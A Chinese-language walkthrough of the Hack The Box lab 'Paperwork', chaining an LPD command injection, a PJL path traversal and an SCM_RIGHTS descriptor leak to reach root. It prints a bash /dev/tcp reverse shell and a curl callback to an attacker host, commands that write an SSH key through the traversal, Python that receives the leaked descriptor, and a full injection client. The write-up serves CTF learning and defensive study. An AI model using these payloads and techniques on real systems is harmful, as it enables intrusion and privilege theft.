# HTB Paperwork 解題筆記

- 靶機 IP:`<TARGET_IP>`
- 網域:`paperwork.htb`
- 難度:Easy / Linux

---

## 第一階段總覽

```
rustscan/nmap → 22 / 80 / 1515 → 80 導向 paperwork.htb,設定 hosts
→ 1515 banner「Archive_Printer is ready and printing.」
→ 1337 內部頁提供 paperwork-archive-v1.02 下載 → 解出 server.py(LPD)
→ server.py 的 J 行流入 shell=True → 命令注入 → 反向 shell 取得 lp
```

---

## 1. 資訊蒐集(Recon)

### 指令

```bash
ping -c2 <TARGET_IP>
rustscan -a <TARGET_IP> -- -sCV -Pn -o rustscan
```

先用 rustscan 快速找出開放的 port,再把結果交給 nmap 做服務與版本偵測。

輸出(`rustscan`):

```
PORT     STATE SERVICE        VERSION
22/tcp   open  ssh            OpenSSH 10.0p2 Ubuntu 5ubuntu5.4
80/tcp   open  http           nginx 1.28.0 (Ubuntu)
|_http-title: Did not follow redirect to http://paperwork.htb/
1515/tcp open  ifor-protocol?
| fingerprint-strings:
|   TerminalServer, TerminalServerCookie:
|_    Archive_Printer is ready and printing.
```

### 各參數的意義

| 參數 | 意義 |
|---|---|
| `-a` | rustscan 指定目標位址 |
| `--` 之後 | 原樣傳給 nmap 的參數 |
| `-sCV` | 預設腳本 + 服務版本偵測 |
| `-Pn` | 不先 ping,直接當作主機在線 |
| `-o rustscan` | nmap 結果存檔 |

### 結果

| Port | 服務 | 版本 |
|---|---|---|
| 22 | SSH | OpenSSH 10.0p2 |
| 80 | HTTP | nginx 1.28.0,導向 `paperwork.htb` |
| 1515 | 未知 | banner `Archive_Printer is ready and printing.` |

80 會導向網域名稱,本機不知道 `paperwork.htb` 對應哪個 IP,先寫進 hosts:

```bash
echo "<TARGET_IP> paperwork.htb" | sudo tee -a /etc/hosts
```

---

## 2. 取得並檢視歸檔程式

`paperwork.htb` 的內部頁(對外由 80 轉入)提供一支 `paperwork-archive-v1.02` 下載,取得後解壓得到 `server.py` —— 即 1515 服務的原始碼。

### 指令

```bash
file paperwork-archive-v1.02.zip
unzip paperwork-archive-v1.02.zip
```

### 觀念:`.crdownload` 副檔名

`.crdownload` 是 Chrome 的「下載中暫存檔」副檔名。Chrome 下載時會先把資料寫到 `<原檔名>.crdownload`,下載完成並通過檢查後才改名成原本的檔名。檔案停在 `.crdownload` 通常有三種原因:

1. 還在下載中。
2. 下載中斷或失敗,留下不完整的檔案。
3. Chrome 把它標成「可能有危險 / 不常見的檔案」,正在等使用者在下載列(或 `chrome://downloads`)按「保留 / Keep」。按下去之前不會改名。

判斷方式:`file` 看檔頭;對 zip 可以用 `unzip -l` 列出內容或 `unzip -t` 測試完整性。檔案不完整時,結尾的 central directory 會缺失,unzip 會報錯。確認完整之後,改名成 `.zip` 就能正常解壓。

### 觀念:如何把 server.py 對應到 1515 服務

判斷 `server.py` 就是靶機 1515 上服務的依據有三個,彼此獨立又互相吻合:

1. 程式碼寫死的 port:`LpdServer(port=1515)`,`bind((ip, 1515))`。
2. Banner 完全一致:nmap 對 1515 的 fingerprint 是 `Archive_Printer is ready and printing.`,程式裡 `self.sock.send(b"Archive_Printer is ready and printing.\n")` 送出的就是同一串。
3. 行為一致,用 nmap 用的 probe 可以解釋:程式只看收到資料的第一個 byte(`command = data[0]`),等於 3 或 4 才回 banner。nmap 的 `TerminalServer` / `TerminalServerCookie` probe 是 RDP 封包,RDP 走 TPKT,第一個 byte 剛好是 `0x03`,所以 nmap 會拿到 banner。反之 `curl` 送出的 HTTP 第一個 byte 是 `G`(0x47),程式什麼都不回就關掉連線,所以 curl 報 `Empty reply from server`。

這只能證明是同一支程式或極接近的版本;下載到的是 v1.02,實際跑的可能有小差異(例如 `VALID_QUEUE` 來自環境變數,值不在原始碼裡),最後仍以無害輸入驗證靶機行為。

---

## 3. 1515 LPD 命令注入取得 lp

`server.py` 模擬 LPD(RFC 1179)。`command == 2` 進入收件流程,佇列名稱要通過 `queue in VALID_QUEUE` 的子字串檢查(空字串是任何字串的子字串,故可繞過)。control file 中以 `J` 開頭的行被取為 `job_name`,直接以 f-string 拼進字串並用 `shell=True` 執行:

```python
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

`job_name` 被單引號包住,故注入需先閉合單引號;輸出導向 `/tmp/archive.log`,目標端看不到結果 → blind 命令注入。

### 盲注驗證(帶外回呼)

先確認輸入會被執行,用一個會打回攻擊機的 payload,再開 HTTP 伺服器觀察請求:

```bash
python3 -m http.server 8000
python3 lpd_client.py <TARGET_IP> -j "'\$(curl http://<KALI_IP>:8000);#"
```

HTTP 伺服器收到來自 `<TARGET_IP>` 的 `GET /`,證明注入成功。`#` 把後面殘留的單引號與 `>> /tmp/archive.log` 註解掉,避免語法錯誤。

### 取得反向 shell

```bash
nc -lvnp 4444
python3 lpd_client.py <TARGET_IP> -j "'\$(bash -c 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1');#"
```

目標端:

```
connect to [<KALI_IP>] from (UNKNOWN) [<TARGET_IP>]
lp@paperwork:/opt/LPDServer$
```

取得 `lp`。穩定 TTY:

```bash
script -qc /bin/bash /dev/null
```

---

## 第二階段:lp → archivist

```
內部枚舉 → 127.0.0.1:1337(Flask 說明頁)、127.0.0.1:9100(jetdirect PJL)
→ chisel 建 SOCKS pivot + proxychains → 打通 9100
→ PJL 列檔讀出 jetdirect.py → 發現 _translate() 未過濾 ../ 的 path traversal
→ FSDOWNLOAD 以 archivist 身份寫入 authorized_keys → ssh 登入 archivist
```

---

## 4. 內部枚舉

### 指令

```bash
grep "sh$" /etc/passwd
find / \( -path /proc -o -path /sys -o -path /run \) -prune -o -user archivist -print 2>/dev/null
ss -tunlp
```

`/etc/passwd` 有 shell 的使用者是 root 與 `archivist`;`archivist` 進不去自己的家目錄。`ss` 顯示本機另有兩個只聽 localhost 的 port:

```
tcp LISTEN 127.0.0.1:1337   (Werkzeug/Flask)
tcp LISTEN 127.0.0.1:9100
```

1337 是說明頁(RFC 1179、佇列 `archive_intake`);9100 無法以 `curl` 取得內容(卡住),符合印表機 raw printing 行為。

### 觀念:`find 2>/dev/null` 與 `-user` / `-prune`

`2>/dev/null` 只把 stderr(fd 2)丟掉,`Permission denied` 這類錯誤訊息因此消失;`find` 找到符合條件的路徑走 stdout,照樣顯示。`-user archivist` 比對的是檔案 inode 的擁有者(stat 結果),不是目前使用者能否存取:只要能列出上層目錄,就能 stat 底下項目的擁有者並列出,即使無法讀取。`/proc/<pid>` 底下是該使用者執行中程序的虛擬檔案,擁有者即該使用者,故整串被列出;`-prune` 讓 find 不進入指定目錄,因與 `-o` 併用,後面必須明確寫 `-print`。

### 觀念:`find -prune` / `-readable` / `-type f` 的差別

- `\( -path /proc -o -path /sys -o -path /run \) -prune -o -user archivist -print`:不進入虛擬檔案系統,盤點 archivist 擁有的所有真實檔案,最快、雜訊最少。
- `-user archivist -readable`:只留 `access(R_OK)` 成功的項目;會漏掉讀不到但存在本身即線索的項目(如 `/home/archivist`)。
- `-user archivist -type f`:只要一般檔案;`/proc` 底下許多也是 type f,仍會混入。

---

## 5. chisel 建立 pivot

9100 只聽 `127.0.0.1`,外部連不到,需由目標主動連回攻擊機建立通道。

目標端(server 模式):

```bash
./chisel_prod server -p 8888 --socks5
```

攻擊機(client,把流量導進本機 1080 的 SOCKS):

```bash
./chisel_prod client -v <TARGET_IP>:8888 socks
```

`/etc/proxychains4.conf` 的 `[ProxyList]` 改為單一行:

```
socks5 127.0.0.1 1080
```

之後工具前面加 `proxychains`,目標寫 `127.0.0.1`,會在目標端解析 → 連到目標自己的 localhost。

### 觀念:nmap 透過 proxychains 要用 `-sT`

proxychains 以 LD_PRELOAD 攔截程式的 libc `connect()`,把連線導進 SOCKS。nmap 以 root 預設用 SYN scan(`-sS`),自行組 raw packet 繞過 `connect()`,proxychains 攔不到,封包其實打在攻擊機自己的 127.0.0.1(latency 近 0、輸出無 `Strict chain ... OK`)。正確用法:`-sT`(TCP connect scan)+ `-Pn` + 明確 `-p`。

---

## 6. 9100 PJL 列舉

### 觀念:PJL 協定基礎

PJL(Printer Job Language,HP 制定)是印表機的工作控制語言,跑在 raw printing port 9100(JetDirect)。每段 PJL 以 UEL(`ESC%-12345X`,即 `\x1b%-12345X`)開頭結尾,中間每行以 `@PJL` 開頭、`\r\n` 結尾;查詢類指令回一段文字,設定類不回應。常用:`INFO ID`(型號)、`INFO FILESYS`、`FSDIRLIST`(列目錄)、`FSUPLOAD`(讀檔)、`FSDOWNLOAD`(寫檔),路徑形如 `0:/...`。`curl` 卡住是因為 9100 不講 HTTP,不認得的內容被當成列印資料吃掉。

### 指令與輸出

```bash
# 以手動送 PJL 查詢(經 proxychains)
# INFO ID / INFO FILESYS / FSDIRLIST
```

```
@PJL INFO ID
HP LASERJET 4ML
@PJL INFO FILESYS
VOLUME TOTAL SIZE FREE SPACE LOCATION LABEL STATUS
0:     1755136    1718272    <HT>     <HT>  READ-WRITE
@PJL FSDIRLIST NAME="0:/" ENTRY=1 COUNT=99
logs TYPE=DIR SIZE=4096
jetdirect.py TYPE=FILE SIZE=5119
```

檔案系統 `0:` 為 READ-WRITE,`0:/` 下有 `logs/` 與 `jetdirect.py`。

### 觀念:shell printf 與 C printf

此處用的是 Unix 標準指令 `printf`(zsh/bash 內建),非 C 函式。它輸出到 stdout 且不自動加換行,適合精確控制每個 byte。`\xNN` 轉成對應 raw byte;送字面 `%` 要寫 `%%`。

### 觀念:UEL 魔術字串 `ESC%-12345X`

`\x1b%%-12345X` 經 printf 送出的實際 bytes 是 `ESC%-12345X`(ESC = 0x1B)。整串叫 UEL(Universal Exit Language),HP 定義的固定魔術字串,意為「重置 / 切換到 PJL」,真印表機用它當列印工作間的分隔符。`-12345` 是規格寫死,照抄。

### 觀念:HP 與印表機協定

HP = Hewlett-Packard,PJL、UEL、PCL 的制定者。1980–90 年代 HP LaserJet 市佔高,其控制語言成為業界事實標準。`INFO ID` 回報 `HP LASERJET 4ML` 即模擬一台老型號 HP 印表機。

### 觀念:jetdirect.py 的輸入入口

操作面上入口是目標 `127.0.0.1:9100` 這個 raw TCP socket,payload 就是送進連線的 PJL 文字,沒有網頁或表單。程式面上讀 socket 的有兩處:`get_line()` 逐 byte 讀到換行組成一行指令;`FSDOWNLOAD` 時 `handle_download` 另外 `recv` SIZE bytes 讀檔案內容(第二段輸入)。資料進入後唯一的檢查是有漏洞的 `_translate()`。

---

## 7. 讀出 jetdirect.py(FSUPLOAD)

### 指令

```bash
( printf '\x1b%%-12345X@PJL FSUPLOAD NAME="0:/jetdirect.py" OFFSET=0 SIZE=5119\r\n\x1b%%-12345X'; sleep 5 ) \
  | proxychains nc 127.0.0.1 9100 > jetdirect.py.raw
```

回傳開頭有一行 `@PJL FSUPLOAD ...` 標頭,之後才是檔案內容。

### 觀念:subshell `( )`

`( )` 括起的指令由子 shell 執行,輸出合流為一個整體一起餵給 nc;不加括號時 `|` 只接最後一個指令。三個指令在同一子 shell 依序跑,最後的 `sleep` 不結束整個括號就不結束,連線得以保持開著。

### 觀念:`sleep` 撐住連線的作用

`printf` 瞬間送完,若無 `sleep`,subshell 立即結束 → pipe 關閉 → nc stdin 收到 EOF → nc 收掉連線退出。此時 server 可能還沒把資料回來(VPN + tunnel 有來回延遲),就會拿到 0 bytes。`sleep` 撐住 subshell 讓連線多開數秒,給 server 時間送完;延遲大就調大。

### jetdirect.py 的漏洞

```python
def _translate(self, path):
    clean = path.replace("0:", "").replace("\\", "/").lstrip("/")
    return os.path.normpath(os.path.join(self._root, clean))
```

只拿掉 `0:`、換斜線、去開頭 `/`,**未過濾 `../`**。root 為 `/home/archivist/printer`,`0:/../.ssh/authorized_keys` 經 `normpath` 後變成 `/home/archivist/.ssh/authorized_keys` → path traversal。程式以 archivist 身份跑,`FSUPLOAD` 可讀、`FSDOWNLOAD` 可寫 archivist 能及的任意檔。

---

## 8. path traversal 寫入公鑰取得 archivist

### 觀念:9100 PJL path traversal 的完整利用鏈(信任邊界的轉移)

1. 9100 只聽 127.0.0.1,需先有能連到目標 localhost 的落腳點 → 即 1515 取得的 lp。
2. 以 chisel SOCKS pivot 讓攻擊機工具經 `127.0.0.1:1080` → tunnel → 目標 `127.0.0.1:9100`。
3. 寫檔動作不是攻擊者做的,是以 archivist 身份跑的程式替攻擊者做的:程式信任路徑字串、未過濾 `../`,被導去寫沙箱外 → confused deputy。
4. 結果 authorized_keys 內容是攻擊者公鑰、擁有者為 archivist、sshd 權限檢查通過 → 以對應私鑰登入,完成 lp → archivist。

### 指令

```bash
ssh-keygen -t ed25519 -f ./archivist_key -N ""
wc -c archivist_key.pub        # 91

( printf '\x1b%%-12345X@PJL FSDOWNLOAD NAME="0:/../.ssh/authorized_keys" SIZE=91\r\n'; \
  cat archivist_key.pub; \
  sleep 2 ) | proxychains nc 127.0.0.1 9100
```

輸出:

```
OK
```

### 觀念:FSDOWNLOAD nc 一行逐段

- `printf`:送 UEL + 指令行,`\r\n` 結尾對應 server `get_line()` 讀到換行為止;`NAME` 用 `../` 穿越,`SIZE` 宣告接著的內容長度。
- `cat archivist_key.pub`:指令行後 server `handle_download` 接著 `recv` 剛好 SIZE bytes 當檔案內容。SIZE 必須等於公鑰實際 byte 數(公鑰 91,私鑰 399)。只送公鑰,私鑰永不上傳。
- `sleep 2`:撐住連線等回應。
- `proxychains nc`:經 SOCKS tunnel 導到目標 9100。成功回 `OK`,失敗 `FILEERROR=1`。

### 登入

```bash
ssh -i archivist_key archivist@<TARGET_IP>
```

```
archivist@paperwork:~$ id
uid=1000(archivist) gid=1000(archivist) groups=1000(archivist)
```

### 觀念:真印表機 vs Python 模擬器

真網路印表機內是嵌入式電腦,9100 與 PJL/PostScript/PCL 解譯器都在其韌體/OS 中,FS 指令操作印表機內部 flash(字型、巨集、暫存列印工作、NVRAM);真機攻擊(PRET 即為此而生)後果停在印表機內。此靶機以 `jetdirect.py` 在一般 Linux 上、以 archivist 身份模擬同套協定,其「檔案系統」只是一個 Linux 目錄,故同一協定層的 path traversal 漏到真實 Linux 檔案系統,轉化為主機上的橫向移動。

---

## 第三階段:archivist → root

```
標準枚舉(SUID/caps/cron)皆無 → ps 發現 root 跑著 paperwork-daemon
→ 讀 /usr/bin/paperwork-daemon:malice 分支用 SCM_RIGHTS 把 root 開的 admin_fd 傳給連線端
→ 以可控的 commands.log 觸發 malice,recvmsg 接收洩漏的 fd → 讀出 ADMIN_PASSWORD
→ su - → root
```

---

## 9. root 提權枚舉

### 指令與結果

```bash
find / -perm -4000 -type f 2>/dev/null     # SUID 全為系統標準檔
getcap -r / 2>/dev/null                     # 只有 mtr-packet cap_net_raw
cat /etc/crontab; ls -la /etc/cron.*        # 全為系統內建
ps -ef | grep root
```

`sudo` 未安裝;SUID / capabilities / cron 皆無可用點。`ps` 顯示 root 跑著兩支自訂程式:

```
root  python3 /root/staging/CorpoSite/app.py      # 原始碼在 /root,不可讀
root  python3 /usr/bin/paperwork-daemon           # 可讀
```

`/usr/bin/paperwork-daemon` 是 Python 腳本、可讀,以靶機名命名 → 優先分析。

---

## 10. paperwork-daemon 的 SCM_RIGHTS fd 洩漏

### 程式邏輯

- 開機以 root 開啟 `/etc/paperwork/admin_pins.conf` → `admin_fd`(root-only 檔的讀 fd,一直握著)。
- 聽 unix socket `/run/paperwork/mgmt.sock`,`chmod 0660`、`chown root:gid1000`(archivist 群組可連)。
- 每個連線 `scan_for_malice()` 讀 **archivist 可寫的** `/home/archivist/printer/logs/commands.log`,含 `FSQUERY`/`FSUPLOAD`/`FSDOWNLOAD` 任一即判為 malice。
  - 乾淨分支:回 `sha256("SYSTEM_CLEAN:" + 密碼)`,只給 hash。
  - malice 分支 `trigger_lockdown(conn)`:`conn.sendmsg(..., SCM_RIGHTS, [log_fd, admin_fd])` 把 fd 傳給連線端。

### 觀念:SCM_RIGHTS fd 洩漏提權

`SCM_RIGHTS` 是 unix socket 傳遞「開啟中檔案描述元」的機制,接收端拿到的 fd 繼承的是**開啟它的程序**的存取權限,而非接收端自身的權限。`admin_fd` 由 root 開啟、指向 root-only 的 `admin_pins.conf`;daemon 在 malice 分支把它傳給連線端,archivist 即使對該檔無權限,也能用收到的 fd 直接讀出 `ADMIN_PASSWORD`。觸發條件全在 archivist 掌握:`commands.log` 由先前的印表機操作寫入(已含 `FSUPLOAD`/`FSDOWNLOAD`),也可自行追加。

---

## 11. 接收洩漏的 fd 取得 root

`SCM_RIGHTS` 需以 `recvmsg` 接收 ancillary data,nc 做不到,故用一小段 Python(於目標端以 archivist 執行):

```python
import socket, os, array
SOCK = "/run/paperwork/mgmt.sock"
LOG  = "/home/archivist/printer/logs/commands.log"
with open(LOG, "a") as f:                      # 武裝 log,確保走 malice 分支
    f.write('@PJL FSUPLOAD NAME="0:/x"\n')
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)
fds = array.array("i")
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_LEN(10 * fds.itemsize))
for level, ctype, cdata in ancdata:
    if level == socket.SOL_SOCKET and ctype == socket.SCM_RIGHTS:
        fds.frombytes(cdata[: len(cdata) - (len(cdata) % fds.itemsize)])
for fd in fds:
    print(os.pread(fd, 4096, 0).decode(errors="replace"))
    os.close(fd)
```

```bash
python3 /tmp/mgmt_recv.py
```

輸出:

```
[*] message: b'ALERT: SECURITY_VIOLATION. FORENSIC_CONTEXT_ATTACHED.'
[*] received fds: [4, 5]
----- fd 5 -----
ADMIN_PASSWORD=<redacted>
```

用讀到的密碼切換 root:

```bash
su -
```

```
root@paperwork:~# id
uid=0(root) gid=0(root) groups=0(root)
```

`su` 吃真實密碼(先前亂猜失敗),以洩漏出的 `ADMIN_PASSWORD` 一次通過。

> 稽核註記:目標跑有 `_laurel`(auditd)且 SELinux/AppArmor enforce,整條路徑會被記錄;收尾時清除留下的 `mgmt_recv.py`、`linpeas.sh`、`archivist_key`、寫入的 `authorized_keys` 與 chisel。

---

## Flags

| Flag | 值 | 來源 |
|---|---|---|
| user.txt | `<redacted>` | `/home/archivist/user.txt` |
| root.txt | `<redacted>` | `/root/root.txt` |

---

## 附錄:lpd_client.py(第 3 步所用)

依 `server.py` 的三段式流程送 LPD 工作:`\x02` + 佇列名一包、子指令標頭一包、control file 內容一包。`-j` 放進 control file 的 `J` 行,即 `job_name` 注入點。

```python
#!/usr/bin/env python3
"""Minimal LPD (RFC 1179) client for the Archive_Printer service on port 1515.

Flow (matches server.py):
  1. \x02<queue>\n                    -> receive-job; server is silent on accept, \x01 on reject
  2. <sub><size> <name>\n              -> subcommand header; server answers \x00
  3. <control file>\x00                -> server answers \x00 \x00, then runs Popen on the J line
"""
import argparse
import socket
import time


def recv_some(s, timeout):
    s.settimeout(timeout)
    try:
        return s.recv(1024)
    except socket.timeout:
        return None


def show(step, data):
    if data is None:
        print(f"[{step}] <no reply>")
    elif data == b"":
        print(f"[{step}] <connection closed>")
    else:
        print(f"[{step}] {data!r}")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("host")
    ap.add_argument("-p", "--port", type=int, default=1515)
    ap.add_argument("-q", "--queue", default="",
                    help="queue name; server checks `queue in VALID_QUEUE` (substring)")
    ap.add_argument("-j", "--job", default="test",
                    help="value placed on the control file's J line (becomes job_name)")
    ap.add_argument("-s", "--sub", type=lambda x: int(x, 0), default=0x02,
                    help="subcommand byte (RFC 1179: 0x02 control file, 0x03 data file)")
    ap.add_argument("-t", "--timeout", type=float, default=3.0)
    a = ap.parse_args()

    control = f"Hkali\nPkali\nJ{a.job}\nldfA001kali\n".encode()

    t0 = time.time()
    with socket.create_connection((a.host, a.port), timeout=a.timeout) as s:
        # 1. receive-job + queue in one packet (server does a single recv)
        s.sendall(b"\x02" + a.queue.encode() + b"\n")
        r = recv_some(s, 1.0)
        show("queue", r)
        if r == b"\x01":
            print("queue rejected")
            return

        # 2. subcommand header
        s.sendall(bytes([a.sub]) + f"{len(control)} cfA001kali\n".encode())
        show("header", recv_some(s, a.timeout))

        # 3. control file + trailing NUL
        s.sendall(control + b"\x00")
        show("content", recv_some(s, a.timeout))
        show("content+", recv_some(s, 1.0))

    print(f"sent J line: {a.job!r}")
    print(f"elapsed: {time.time() - t0:.2f}s")


if __name__ == "__main__":
    main()
```
